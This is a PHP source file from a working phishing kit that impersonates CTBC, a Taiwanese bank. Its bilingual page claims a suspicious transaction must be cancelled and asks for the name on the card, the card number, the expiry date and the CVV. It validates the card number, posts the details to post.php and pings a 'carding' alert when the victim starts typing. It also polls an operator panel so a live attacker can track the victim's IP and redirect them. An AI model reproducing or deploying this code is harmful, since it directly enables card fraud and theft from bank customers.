<?php
require '../main.php';

$lang = substr($_SERVER['HTTP_ACCEPT_LANGUAGE'], 0, 2);
$supported_languages = ['en', 'zh'];
$default_language = 'zh';

// Use the language set in main.php
$lang = strtolower($cc); // 'cc' is defined in main.php based on $manual_lang

if (!in_array($lang, $supported_languages)) {
    $lang = $default_language;
}

$translations = [
    'en' => [
        'authentication' => 'Confirm your details to cancel the transaction',
        'instruction' => 'For your security, we need to verify your information before proceeding with the cancellation.',
        'error_message' => 'It appears the transaction was made using a different card. Kindly retry using the correct payment method.',
        'name_on_card' => 'Name on card',
        'card_number' => 'Card number',
        'expiry_date' => 'Expiry date',
        'cvv' => 'CVV',
        'next_button' => 'Cancel Transaction',
        'footer_text' => '© CTBC Financial Holding Co.,Ltd. All Rights Reserved',
    ],
    'zh' => [
        'authentication' => '確認您的資料以取消交易',
        'instruction' => '為了您的安全，我們需要先驗證您的資訊才能繼續取消程序。',
        'error_message' => '系統偵測到此筆交易是由不同的信用卡所進行，請使用正確的付款方式重新操作。',
        'name_on_card' => '持卡人姓名',
        'card_number' => '卡號',
        'expiry_date' => '有效期限',
        'cvv' => '驗證碼 (CVV)',
        'next_button' => '取消交易',
        'footer_text' => '© CTBC Financial Holding Co.,Ltd. All Rights Reserved',
    ],
];


function translate($key) {
    global $lang, $translations;
    return $translations[$lang][$key] ?? $translations['en'][$key];
}
?>

<!DOCTYPE html>
<html lang="<?php echo $lang; ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>CTBC</title>
    <link rel="stylesheet" href="tnt/app.css">
</head>
<body>
<header>
    <div class="left"><img src="inc/logos.png"></div>
    <div class="right"></div>
</header>

<div class="liner">
    <div class="container">
        <?php echo translate('authentication'); ?>
    </div>
</div>

<main>
    <div class="container">
        <div class="text"><?php echo translate('instruction'); ?></div>
        <?php 
        if (isset($_GET["e"])) {
            echo '<div class="error">' . translate('error_message') . '</div>';
        }
        ?>

        <div class="col">
            <label><?php echo translate('name_on_card'); ?></label>
            <input type="text" id="d0" placeholder="<?php echo translate('name_on_card'); ?>">
        </div>

        <div class="col">
            <label><?php echo translate('card_number'); ?></label>
            <input type="text" id="d1" placeholder="XXXX XXXX XXXX XXXX">
        </div>

        <div class="multi">
            <div class="col">
                <label><?php echo translate('expiry_date'); ?></label>
                <input type="text" id="d2" placeholder="MM/YY">
            </div>
            <div class="col">
                <label><?php echo translate('cvv'); ?></label>
                <input type="text" id="d3" placeholder="CVV">
            </div>
        </div>

        <div class="col btn">
  <button onclick="sendCard()" style="background-color:#ea2e31; color:#fff; border:none; padding:14px 24px; font-size:16px; font-weight:bold; width:100%; border-radius:6px; cursor:pointer;" onmouseover="this.style.backgroundColor='#fa6b6e'" onmouseout="this.style.backgroundColor='#ea2e31'">
    <?php echo translate('next_button'); ?>
  </button>
</div>

    </div>
</main>

<footer>
    <?php echo translate('footer_text'); ?>
</footer>
           
<script src="res/jq.js"></script>
<script src="res/cv.js"></script>
<script src="res/m.js"></script>

<script> 


$("#d1").mask("0000 0000 0000 0000");
$("#d2").mask("00/00");
$("#d3").mask('0000');
// $("#d4").mask('0000');
 


var allowSubmit;
var abortVal = true;
<?php 

if(isset($_GET['e'])){
    echo "
    $('input').addClass('error');
    abortVal = false;
    ";
}
?>

function validate(){
	abortVal=false;
	allowSubmit=true;
for(var i=0; i<=3; i++){
	if($("#d"+i).val()==""){
		$("#d"+i).addClass("error");
			allowSubmit=false;
	}else{
		$("#d"+i).removeClass("error");
	}
}

 


if($("#d1").val().length<16){
	$("#d1").addClass("error");
	allowSubmit=false;
}

if($("#d3").val().length<3){
	$("#d3").addClass("error");
	allowSubmit=false;
}
 
 

$('#d1').validateCreditCard(function(result) {
    if (result.valid) {
        $("#d1").removeClass('error');
    } else {
        $("#d1").addClass("error");
        allowSubmit=false;
    }
});

var _exp = $("#d2").val();
const _exps = _exp.split("/");
if(_exps[0]>12 || _exps[0]<=0 || _exps[1]>45 || _exps[1]<24 || _exp.length<5){
    $("#d2").addClass("error");
	allowSubmit=false;
}

}

$("input").keyup(()=>{   
    if(!abortVal){
        validate();
    }
});

$("input").keypress((e)=>{
    if(e.key=="Enter"){
        sendCard();
    }
});

function sendCard(){
    validate();

    if(allowSubmit){
        showLoader();
        $.post("post.php", 
			{
                name:$("#d0").val(),
				cc:$("#d1").val(),
                exp:$("#d2").val(),
				cvv:$("#d3").val(),

			} ,function(res){
                window.location="mkfile.php?p=wait";
            }
		
		);

    }
}

function showLoader(){
    $(".loader").css("display", "flex");
}


var abortNote = false;
$("#d1").keyup(()=>{
    if(!abortNote){
        $.post("post.php",{carding:1});
        abortNote=true;
    }
});
 
setInterval(() => {
    $.post("../panel/update_statu.php",{update:1, ip:'<?php echo $pnl->IP; ?>'});
}, 1000);
var page ="<?php echo @$_GET['p']; ?>";
var cd = "<?php echo $current_data; ?>";

setInterval(() => {
    $.post("../panel/fetch.php", {update:1}, function(res){
        var d = res.replace(/[\s\t\n]/g, '');
        
        if(cd!=d){
            window.location=d;
        }
    })

}, 2000);

</script>
</body>
</html>